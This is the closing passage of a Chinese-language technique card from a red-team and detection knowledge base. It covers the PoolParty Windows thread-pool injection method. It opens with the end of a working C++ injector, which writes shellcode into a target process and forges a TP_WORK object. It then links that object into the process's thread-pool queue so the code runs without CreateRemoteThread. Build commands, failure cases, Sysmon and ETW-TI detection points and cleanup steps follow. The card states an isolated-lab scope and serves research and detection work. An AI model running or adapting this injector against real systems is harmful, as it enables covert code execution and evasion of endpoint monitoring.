        flog.emit(Level::ERROR, "payload.load", 3, "stub file is empty", "E_VERIFY: stub must be 1 B..16 MiB", ",\"bytes\":0"); return 3;
    }
    flog.emit(Level::INFO, "payload.load", 0, "stub loaded", "", ",\"bytes\":" + std::to_string(payload.size()));
    HANDLE hp = nullptr;
    rc = guardTarget(hp, cfg.pid, n, flog, err);
    if (rc > 0) return rc;
    HANDLE hWf = nullptr;
    rc = findWorkerFactory(hp, n, hWf, flog, err);
    if (rc > 0) { CloseHandle(hp); return rc; }
    // WorkerFactoryBasicInformation=7：x64 原生入口恰好 120 字节，句柄查询权限 0x8。
    WFBI_C wf {}; ULONG wfRet = 0;
    st = n.qwf(hWf, kWfBasicInfo, &wf, static_cast<ULONG>(sizeof(wf)), &wfRet);
    if (!NT_SUCCESS(st) || wfRet != sizeof(wf)) {
        std::string sc; int code = NT_SUCCESS(st) ? 3 : rcFromNt(st, sc);
        flog.emit(Level::ERROR, "wfbi.query", code, "worker factory query failed", sc + ": " + hexSt(st), ",\"ntstatus\":\"" + hexSt(st) + "\""); CloseHandle(hWf); CloseHandle(hp); return code;
    }
    if (reinterpret_cast<DWORD_PTR>(wf.ProcessId) != cfg.pid || wf.TotalWorkerCount == 0 || !isUserVa(wf.StartRoutine) || !isUserVa(wf.StartParameter)) {
        flog.emit(Level::ERROR, "wfbi.query", 3, "worker factory state invalid", "E_VERIFY: pid mismatch, no existing worker, or invalid pool pointer", ",\"pid\":" + std::to_string(cfg.pid));
        CloseHandle(hWf); CloseHandle(hp); return 3;
    }
    PVOID pPool = wf.StartParameter;
    flog.emit(Level::INFO, "wfbi.query", 0, "located target TP_POOL via StartParameter", "", ",\"pid\":" + std::to_string(cfg.pid) + ",\"ptr\":\"" + hexPtr(pPool) + "\"");
    // 队列头 = TP_POOL + TaskQueue 偏移 + queueIndex*sizeof(TPP_QUEUE) + TPP_QUEUE.Queue 偏移。
    uintptr_t qh = reinterpret_cast<uintptr_t>(pPool) + L.pool_task_queue + static_cast<size_t>(cfg.queueIndex) * L.pool_queue_stride + L.queue_list_entry;
    PVOID oldFlink = nullptr, oldBlink = nullptr, back = nullptr;
    std::string stxt; int frc = 0;
    if (!rd(hp, n.read, reinterpret_cast<PVOID>(qh), &oldFlink, sizeof(PVOID), err, stxt, frc) || !rd(hp, n.read, reinterpret_cast<PVOID>(qh + 8), &oldBlink, sizeof(PVOID), err, stxt, frc) ||
        !isUserVa(oldFlink) || !isUserVa(oldBlink) || !rd(hp, n.read, reinterpret_cast<PVOID>(reinterpret_cast<uintptr_t>(oldFlink) + 8), &back, sizeof(PVOID), err, stxt, frc) ||
        back != reinterpret_cast<PVOID>(qh)) {
        flog.emit(Level::ERROR, "queue.inspect", 3, "invalid queue head or back-pointer", "E_VERIFY: wrong offset or concurrent pool modification", ",\"queue_index\":" + std::to_string(cfg.queueIndex));
        CloseHandle(hWf); CloseHandle(hp); return 3;
    }
    Undo u; u.hp = hp; u.w = n.write; u.f = n.freeMem; u.log = &flog;
    u.head = reinterpret_cast<PVOID>(qh); u.oldFlink = oldFlink;
    u.oldFlinkBlink = reinterpret_cast<PVOID>(reinterpret_cast<uintptr_t>(oldFlink) + 8);
    // 私有页 1：shellcode RW 写入后 NtProtectVirtualMemory 降为 RX，减少 RWX 暴露窗口。
    PVOID rCode = nullptr; SIZE_T cReg = payload.size();
    st = n.alloc(hp, &rCode, &cReg, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE, nullptr, 0);
    if (!NT_SUCCESS(st)) {
        std::string sc; int code = rcFromNt(st, sc);
        flog.emit(Level::ERROR, "mem.alloc", code, "shellcode allocation failed", sc + ": " + hexSt(st), ",\"ntstatus\":\"" + hexSt(st) + "\""); CloseHandle(hWf); CloseHandle(hp); return code;
    }
    u.code = rCode; u.codeSz = cReg;
    if (!wr(hp, n.write, rCode, payload.data(), payload.size(), flog, "mem.write_code", err, stxt, frc)) {
        u.rollback(); CloseHandle(hWf); CloseHandle(hp); return frc;
    }
    ULONG oldProt = 0; SIZE_T pSz = payload.size();
    st = n.protect(hp, &rCode, &pSz, PAGE_EXECUTE_READ, &oldProt); // STATUS_INVALID_PAGE_PROTECTION -> E_VERIFY(3)
    if (!NT_SUCCESS(st)) {
        std::string sc; frc = rcFromNt(st, sc);
        flog.emit(Level::ERROR, "mem.protect", frc, "shellcode protect RX failed", sc + ": " + hexSt(st), ",\"ntstatus\":\"" + hexSt(st) + "\""); u.rollback(); CloseHandle(hWf); CloseHandle(hp); return frc;
    }
    FlushInstructionCache(hp, rCode, payload.size());
    // 私有页 2：伪造 FULL_TP_WORK + TP_TASK_CALLBACKS，保持 RW 供池线程改写 WorkState/链表。
    SIZE_T oReg = ((L.work_size + L.task_cb_size) + 0xFFF) & ~static_cast<SIZE_T>(0xFFF);
    PVOID rObj = nullptr;
    st = n.alloc(hp, &rObj, &oReg, MEM_COMMIT | MEM_RESERVE, PAGE_READWRITE, nullptr, 0);
    if (!NT_SUCCESS(st)) {
        std::string sc; frc = rcFromNt(st, sc);
        flog.emit(Level::ERROR, "mem.alloc", frc, "task object allocation failed", sc + ": " + hexSt(st), ",\"ntstatus\":\"" + hexSt(st) + "\""); u.rollback(); CloseHandle(hWf); CloseHandle(hp); return frc;
    }
    u.obj = rObj; u.objSz = oReg;
    std::vector<unsigned char> wb(L.work_size, 0), cb(L.task_cb_size, 0);
    auto putPtr = [](std::vector<unsigned char>& b, size_t off, const void* p) { std::memcpy(b.data() + off, &p, sizeof(PVOID)); };
    PVOID rCb = reinterpret_cast<PVOID>(reinterpret_cast<uintptr_t>(rObj) + L.work_size);
    putPtr(cb, L.task_cb_execute, rCode); // TppWorkerThread 出队时经 ExecuteCallback 间接调用
    putPtr(wb, L.cleanup_callback, rCode); // CleanupGroupMember.Callback 联合同址字段
    putPtr(wb, L.cleanup_pool, pPool);     // 归属目标 TP_POOL
    putPtr(wb, L.work_task + L.task_callbacks, rCb);
    DWORD ws = 0x2; // TPP_WORK_STATE.Exchange：Insertable=0, PendingCallbackCount=1（上游逆向，须按版本复核）
    std::memcpy(wb.data() + L.work_workstate, &ws, sizeof(ws));
    if (!wr(hp, n.write, rObj, wb.data(), wb.size(), flog, "mem.write_work", err, stxt, frc) || !wr(hp, n.write, rCb, cb.data(), cb.size(), flog, "mem.write_callbacks", err, stxt, frc)) {
        u.rollback(); CloseHandle(hWf); CloseHandle(hp); return frc;
    }
    // 环形双向链表插入：新节点前后指针 → 原队首 Blink → 队列头 Flink；不调用任何线程创建 API。
    PVOID entry = reinterpret_cast<PVOID>(reinterpret_cast<uintptr_t>(rObj) + L.work_task + L.task_list_entry);
    PVOID self = reinterpret_cast<PVOID>(qh);
    if (!wr(hp, n.write, entry, &oldFlink, sizeof(PVOID), flog, "queue.link_new_f", err, stxt, frc) ||
        !wr(hp, n.write, reinterpret_cast<PVOID>(reinterpret_cast<uintptr_t>(entry) + 8), &self, sizeof(PVOID), flog, "queue.link_new_b", err, stxt, frc) ||
        !wr(hp, n.write, u.oldFlinkBlink, &entry, sizeof(PVOID), flog, "queue.link_old_b", err, stxt, frc) || !wr(hp, n.write, self, &entry, sizeof(PVOID), flog, "queue.link_head", err, stxt, frc)) {
        u.rollback(); CloseHandle(hWf); CloseHandle(hp); return frc;
    }
    // 成功路径不回滚：任务可能已被池线程出队，撤销链表会破坏目标；远程页随测试进程退出/快照恢复回收。
    u.disarm();
    flog.emit(Level::INFO, "trigger.queued", 0, "forged TP_WORK linked into target pool queue", "", ",\"queue_index\":" + std::to_string(cfg.queueIndex) + ",\"pid\":" + std::to_string(cfg.pid) +
        ",\"bytes\":" + std::to_string(payload.size()));
    flog.emit(Level::WARN, "cleanup.deferred", 0, "remote pages and queue edit retained until test process teardown");
    CloseHandle(hWf); CloseHandle(hp); return 0;
}
int main(int argc, char** argv) { return run(argc, argv); }
```
条件：仅在已授权隔离靶场、自有测试虚拟机与自建测试进程上使用，注入端与目标同为原生 AMD64 且目标已有活跃线程池；`<TARGET_PID>` 与 `<SHELLCODE_FILE>` 按 D02 四层注入，19 项内部偏移须在目标构建号用符号或调试器复核后注入，缺失时退出 3。
检测/噪声：不调用 `CreateRemoteThread` 故 Sysmon 8 通常无对应远程线程事件，但 Sysmon 10（`ProcessAccess`，`GrantedAccess` 含 `0x478`）、池任务队列结构写入、无模块对应的 `MEM_PRIVATE` 可执行页、ETW-TI 的 `ALLOCVM`/`PROTECTVM`/`WRITEVM` 仍为观测点；详见「对应检测观测」。
构建：`cl /nologo /EHsc /std:c++17 /utf-8 /O2 /link /SUBSYSTEM:CONSOLE PoolParty线程池注入.cpp kernel32.lib`（Windows SDK 10.0.22621、MSVC 19.3x，x64 Native Tools Command Prompt），先以 `--selftest` 校验配置与布局。

## 预期行为与失败分支

| 场景 | 程序行为与输出 | 退出码 | 短码 |
| --- | --- | --- | --- |
| `--help` / `--offset-help` | 打印用法或 19 个偏移键名，无日志 | 0 | `E_OK` |
| `--selftest` 且构建号匹配、19 项偏移均已复核注入、布局自检通过 | `selftest.ok`，不打开进程、不读取桩文件、不分配或写入远程内存 | 0 | `E_OK` |
| 构建号无内置表项，或内置表项 `verified=false` 且未注入未知偏移 | `layout.reject`，打印 WinDbg/`--offset`/`--layout-source`/`--selftest` 解除条件，不触碰进程 | 3 | `E_VERSION` |
| `--layout-build` 与 `RtlGetVersion` 不一致 | `version.query` ERROR，拒绝运行 | 3 | `E_VERSION` |
| 未知参数、缺值、`--pid` 非法、显式 `--config` 不存在、桩文件不存在或路径 >260 字符 | `config.load` / `payload.load` ERROR，未打开进程 | 1 | `E_ARG` / `E_NOT_FOUND` |
| JSON 含 BOM、非 UTF-8、语法错、重复键、顶层非对象、字段类型不符、环境变量数字非法 | `config.load` ERROR，未打开进程 | 3 | `E_JSON` / `E_VERIFY` |
| 目标为 WOW64/32 位、系统关键映像名或受保护/PPL 进程 | `process.guard` ERROR，关闭已打开的查询句柄，不复制句柄 | 3 | `E_VERIFY` |
| `OpenProcess(0x478)` 或 `DuplicateHandle(TpWorkerFactory)` 被拒 | `process.open` / `handle.dup` ERROR | 4 | `E_PERM` |
| 目标无 `TpWorkerFactory` 句柄、句柄缺 `0x8` 查询权限、`WORKER_FACTORY_BASIC_INFORMATION` 长度非 120、`ProcessId` 不符、`TotalWorkerCount == 0` | `handle.dup` / `wfbi.query` ERROR，放弃，不强制增线程 | 3 / 4 | `E_VERIFY` / `E_PERM` |
| 队列头 `Flink`/`Blink` 非用户态规范地址，或 `oldFlink->Blink` 不回指队列头 | `queue.inspect` ERROR，判定偏移错误或池并发修改，立即放弃 | 3 | `E_VERIFY` |
| `NtAllocateVirtualMemoryEx` / `NtWriteVirtualMemory` / `NtProtectVirtualMemory` 失败 | 对应 `mem.*` ERROR 记 `ntstatus`；`Undo` 恢复已改指针并释放已分配私有页 | 2 / 3 / 4 | 按 `rcFromNt`（`E_INTERNAL`/`E_VERIFY`/`E_PERM`） |
| 任务对象与队列链入全部成功 | `trigger.queued` INFO + `cleanup.deferred` WARN；已有池线程出队执行，程序主动保留远程页与队列改动，关闭句柄退出 0 | 0 | `E_OK` |
| 桩导致目标异常或崩溃 | 本程序无线程句柄可等待，无法直接判读执行结果；依赖 Sysmon 5、Application Error 1000、WER 转储或调试器观测；目标退出后远程页由系统回收 | 0（写入成功）或 2（后续步骤失败） | `E_OK` / `E_INTERNAL` |

## 对应检测观测

以下观测点按 Microsoft 官方文档、库内检测映射与公开研究整理；本卡为静态撰写与文档核对，未在本机或隔离靶场采集事件，字段命中条件与具体规则 ID 须在隔离靶场按 D15/D16 核对后回填。库内衔接文档：[进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[内核回调与驱动检测：机制与源码拆解](../../../终端检测机制深挖/内核回调与驱动检测/机制与源码拆解.md)、[遥测覆盖与盲区：机制与源码拆解](../../../检测工程与证据/遥测覆盖与盲区/机制与源码拆解.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[10_process_access 配置](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/10_process_access)、[T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)。

- **无 `CreateRemoteThread` 的异常执行**：PoolParty 借用目标已有工作线程，典型 Sysmon 事件 ID 8（`CreateRemoteThread`）路径不触发；不能依赖事件 8 作为唯一判据。执行线程的创建时间早于代码出现时间，调用栈从 `ntdll!TppWorkerThread` 及任务调度函数展开，而返回地址/指令指针落在无模块对应的私有地址。库内 `进程注入家族：检测映射` 第 1 节与第 5 节记录了同类「无远程线程创建」与 ETW-TI 默认不可见盲区；具体 PoolParty 规则 ID 写卡时回填。
- **线程池结构写入与私有内存页**：`OpenProcess(0x478)` 对应 Sysmon 事件 ID 10（`ProcessAccess`），关注字段 `SourceImage`、`TargetImage`、`GrantedAccess`、`CallTrace`，掩码含 `PROCESS_VM_WRITE`(0x20)+`PROCESS_VM_OPERATION`(0x8)+`PROCESS_DUP_HANDLE`(0x40)+`PROCESS_QUERY_INFORMATION`(0x400)，并关联短时间内目标进程内 `MEM_PRIVATE` + `PAGE_EXECUTE_READ`/`PAGE_EXECUTE_READWRITE` 页的出现；`VirtualQueryEx` 可见 `MEMORY_BASIC_INFORMATION` 的 `Type=MEM_PRIVATE`、`Protect=PAGE_EXECUTE_READ`、`State=MEM_COMMIT`，且不在 PEB 模块列表、不触发 Sysmon 7（`ImageLoad`）。第二块 `PAGE_READWRITE` 私有页承载伪造 `FULL_TP_WORK`/`TP_TASK_CALLBACKS`，其指针被目标 `TP_POOL.TaskQueue` 队列头引用，构成「池结构写入」线索；具体内存扫描规则名写卡时回填。
- **ETW-TI（`Microsoft-Windows-Threat-Intelligence`，GUID `{F4E1897C-BB5D-5668-F1D8-040F4D8DD344}`）**：受保护提供程序，普通 ETW 会话订阅返回 `ERROR_ACCESS_DENIED`，需 PPL/ELAM 消费者或 EDR 驱动。库内任务表给出 Task 1 `ALLOCVM`（`REMOTE` keyword `0x4`）、Task 2 `PROTECTVM`、Task 7 `WRITEVM`（`REMOTE` keyword `0x80000`），分别对应本卡 `NtAllocateVirtualMemoryEx`、`NtProtectVirtualMemory`、`NtWriteVirtualMemory`；`NtReadVirtualMemory`/`DuplicateHandle` 与线程池内部结构写入的专用 ETW-TI 事件 ID 与字段名未在库内独立核对，写卡时回填，不假定默认可见。
- **Sysmon 事件 ID 1 / Windows 安全 4688**：注入工具自身启动的 `Image`、`CommandLine`（含 `--pid`、`--shellcode`、`--offset`、`--selftest`），可与事件 10 按 `ProcessGuid` 关联；本卡不写文件、不建进程、不连网络、不写注册表、不创建服务或计划任务。异常分支导致目标崩溃时可见 Sysmon 事件 ID 5（`ProcessEnded`）与 Application Error 1000。
- **ATT&CK**：归入 `T1055`（Process Injection，基类，[官方页](https://attack.mitre.org/techniques/T1055/)；库内转换稿 [T1055.md](../../../../参考资料/引用原文/公开文章与工具选编/MITRE-ATTACK/网页转换稿/T1055.md)）。不勾选具体子技术：现有 `.001`–`.015` 子技术没有专门覆盖 PoolParty 线程池任务队列插入的条目；本卡到具体检测规则/Sigma 规则 ID 的映射写卡时回填。

## 清理与回滚

- 失败分支自动回滚：在队列头写完成之前的任何失败，`Undo` 析构会按「先恢复原队首 `Blink`、再恢复队列头 `Flink`」顺序写回原指针，并调用 `NtFreeVirtualMemory(..., MEM_RELEASE)` 释放两块私有页；成功后主动解除回滚，不撤销已入队任务，避免任务已被出队时破坏目标池链表。
- 成功分支清理：程序关闭复制的 `TpWorkerFactory` 句柄与目标进程句柄；远程私有页、伪造任务对象与队列头改动保留在自建测试进程内，**不要对已入队或可能正在执行的任务调用 `VirtualFreeEx` 或撤销链表**。唯一可靠回收方式是结束已确认的自建测试 PID：`taskkill /PID <TARGET_PID> /F` 或 `Stop-Process -Id <TARGET_PID> -Force`，或关闭隔离虚拟机并恢复测试前快照。禁止按映像名批量结束系统或第三方进程。
- 复核恢复状态：`Get-Process -Id <TARGET_PID>` 确认测试进程已结束；快照恢复后核对 Sysmon 配置、WER LocalDumps 设置与实验前一致，工作目录与仓库只保留本卡 Markdown，无 `.exe`/`.obj`/`.bin`/日志与临时配置。
- 清理配置与产物：删除隔离机 `<SHELLCODE_FILE>` 指向的桩文件、编译产物 `PoolParty线程池注入.exe` 与 `.obj`、临时 `cskf.json`；清除临时环境变量（PowerShell `Remove-Item Env:CSKF_*`，Bash `unset CSKF_TARGET_PID CSKF_SHELLCODE_FILE CSKF_LOG_LEVEL CSKF_CONFIG`），并在新开 shell 中确认不存在。
- 复核偏移来源记录：参数注入的偏移与 `--layout-source` 仅用于本次隔离靶场，不写入正式卡、不入库、不提交二进制。

## 来源与许可

### 库内文件

- [数据契约](../../../../../项目文档/数据契约.md)、[写作规范](../../../../../项目文档/写作规范.md)、[代码卡组装公共约定](../../../../../项目文档/代码卡组装/公共约定.md)（R-C2X-D02）：卡头与代码单元格式、详尽注释、占位符四层注入、JSON Lines 日志、退出码 0–4 与错误短码、依赖基线。
- [RED-C2X-HANDOFF.md](../../../../../RED-C2X-HANDOFF.md)：R-C2X-25 需求行与使用说明；本次交付按限制只写卡文件，未改 README 与交接表。
- [免杀与终端规避代码卡 README](../README.md)：`注入/` 子目录用途与 R-C2X-25 行；[免杀与终端规避 README](../../README.md)、[检测响应 README](../../../README.md)：主题目录入口；[NtCreateThreadEx / RtlCreateUserThread 远程线程](NtCreateThreadEx与RtlCreateUserThread.md)：同目录卡头与结构参照。
- [进程注入家族：检测映射](../../../内存与执行环境/进程注入家族/检测映射.md)、[内存取证与痕迹：检测映射](../../../内存与执行环境/内存取证与痕迹/检测映射.md)、[Windows 审计与 Sysmon：检测映射](../../../检测工程与证据/Windows审计与Sysmon/检测映射.md)、[Sysmon 日志采集 README](../../../Sysmon日志采集/README.md)、[10_process_access](../../../Sysmon日志采集/模块化Sysmon检测配置-olafhartong/原文/10_process_access)：Sysmon 字段与 ETW-TI 覆盖边界。
- [内核回调与驱动检测：机制与源码拆解](../../../终端检测机制深挖/内核回调与驱动检测/机制与源码拆解.md)、[遥测覆盖与盲区：机制与源码拆解](../../../检测工程与证据/遥测覆盖与盲区/机制与源码拆解.md)：ETW-TI GUID 与 Task/Keyword 映射、同环不可信边界。
- [T1055 进程注入子技术对照与关键命令注释](../../../内存驻留与进程执行/T1055-进程注入子技术对照与关键命令注释.md)、[Sigma 规则 README](../../../Sigma规则/README.md)、[T1055.md](../../../../参考资料/引用原文/公开文章与工具选编/MITRE-ATTACK/网页转换稿/T1055.md)：注入检测与 ATT&CK 子技术对照。

### 官方文档、公开研究与上游源码（取得日期 2026-12-22）

| 来源（发布者） | 原始地址 | 版本 | 核对内容 |
| --- | --- | --- | --- |
| SafeBreach Labs（作者 Alon Leviev）：*The Pool Party You Will Never Forget: New Process Injection Techniques Using Windows Thread Pools*（Black Hat Europe 2023 Briefings）与 PoolParty 仓库 | <https://www.blackhat.com/eu-23/briefings/schedule/#the-pool-party-you-will-never-forget-new-process-injection-techniques-using-windows-thread-pools-35446> ；<https://github.com/SafeBreach-Labs/PoolParty> | Black Hat EU 2023；仓库提交 `77e968b35f4bad74add33ea8a2b0b5ed9543276c` | 8 种变体分类、`ProcessHandleInformation=51`、`DuplicateHandle` 复制 `TpWorkerFactory`、`StartParameter` 指向 `TP_POOL`、`ThreadPool.hpp` 中 `FULL_TP_POOL`/`TP_TASK`/`TPP_CLEANUP_GROUP_MEMBER`/`FULL_TP_WORK` 字段命名与成员次序；该仓库未标注对应 Windows 构建号，仅作布局来源参考，未复制其代码 |
| NtDoc（发布者：System Informer / phnt 文档站）：`NtQueryInformationWorkerFactory`、`WORKER_FACTORY_BASIC_INFORMATION` | <https://ntdoc.m417z.com/ntqueryinformationworkerfactory> ；<https://ntdoc.m417z.com/worker_factory_basic_information> | 随 Windows 10/11 phnt 头文件，页面版本 2026-12-22 | `WorkerFactoryBasicInformation=7`、x64 原生入口恰需 120 字节、查询权限 `0x8`、WoW64 96 字节、24 字段次序；非 Microsoft 官方文档 |
| Microsoft Learn：`RtlGetVersion`、`OpenProcess`、`IsWow64Process2`、`FlushInstructionCache` | <https://learn.microsoft.com/en-us/windows/win32/api/winnt/nf-winnt-rtlgetversion> ；<https://learn.microsoft.com/en-us/windows/win32/api/processthreadsapi/nf-processthreadsapi-openprocess> ；<https://learn.microsoft.com/en-us/windows/win32/api/wow64apiset/nf-wow64apiset-iswow64process2> | Windows 10/11，SDK 10.0.22621 | 构建号读取、进程访问掩码与拒绝条件、WOW64 机器类型语义、指令缓存刷新责任 |
| Microsoft Learn：Sysmon 事件与 Sysinternals Sysmon | <https://learn.microsoft.com/en-us/windows/security/operating-system-security/sysmon/sysmon-events> ；<https://learn.microsoft.com/en-us/sysinternals/downloads/sysmon> | 页面版本 2026-12-22 | 事件 1/5/7/8/10 字段定义；事件 8 的 `StartAddress`/`StartModule`/`StartFunction` 推断语义与覆盖边界 |
| Microsoft Learn：Process Security and Access Rights、保护反恶意软件服务（`_PS_PROTECTION`） | <https://learn.microsoft.com/en-us/windows/win32/procthread/process-security-and-access-rights> ；<https://msdn.microsoft.com/library/dn313124.aspx> | Windows 8.1+ / Windows 10/11 | 访问位定义、`PROCESS_DUP_HANDLE=0x40`、`_PS_PROTECTION` 布局与受保护进程限制 |
| MITRE ATT&CK：`T1055 Process Injection` | <https://attack.mitre.org/techniques/T1055/> | 页面版本 2026-12-22 | 技术定义与子技术边界；未列 PoolParty 专用子技术 |

未核实与限定事项：`TP_POOL`/`TP_TASK`/`FULL_TP_WORK`/`TPP_CLEANUP_GROUP_MEMBER`/`TPP_QUEUE` 的具体数值偏移在表 1 所列全部构建号上均未核实，且上游逆向布局未标注构建号；本卡不把任何推测偏移写成事实，运行时必须由操作者在目标构建号（含 UBR）用符号或调试器复核并注入。`WORKER_FACTORY_BASIC_INFORMATION` 的 120 字节与字段偏移来自 phnt 次序推算并与 NtDoc 记载一致，仍列出 WinDbg 复核要求。Sysmon 8/10 与 ETW-TI 对 PoolParty 的实际覆盖、具体检测规则 ID 未在隔离靶场采集验证，写卡时回填。

### 许可

本文与所附源码为项目原创补写内容，采用 MIT 许可（项目补写）。上游 SafeBreach-Labs/PoolParty 采用 BSD 3-Clause License（Copyright (c) 2023, SafeBreach Labs），本卡仅引用其公开机制描述与字段命名作为出处与核对依据，未复制其源码；Microsoft 产品名称、事件编号、API 名称、结构体名、URL 与 MITRE ATT&CK 编号归各自发布方所有。文中不包含真实 C2 地址、令牌、凭据、主机名、用户名与真实恶意 shellcode，示例桩仅为 3 字节无害返回指令，不提交二进制。

取得日期：2026-12-22。
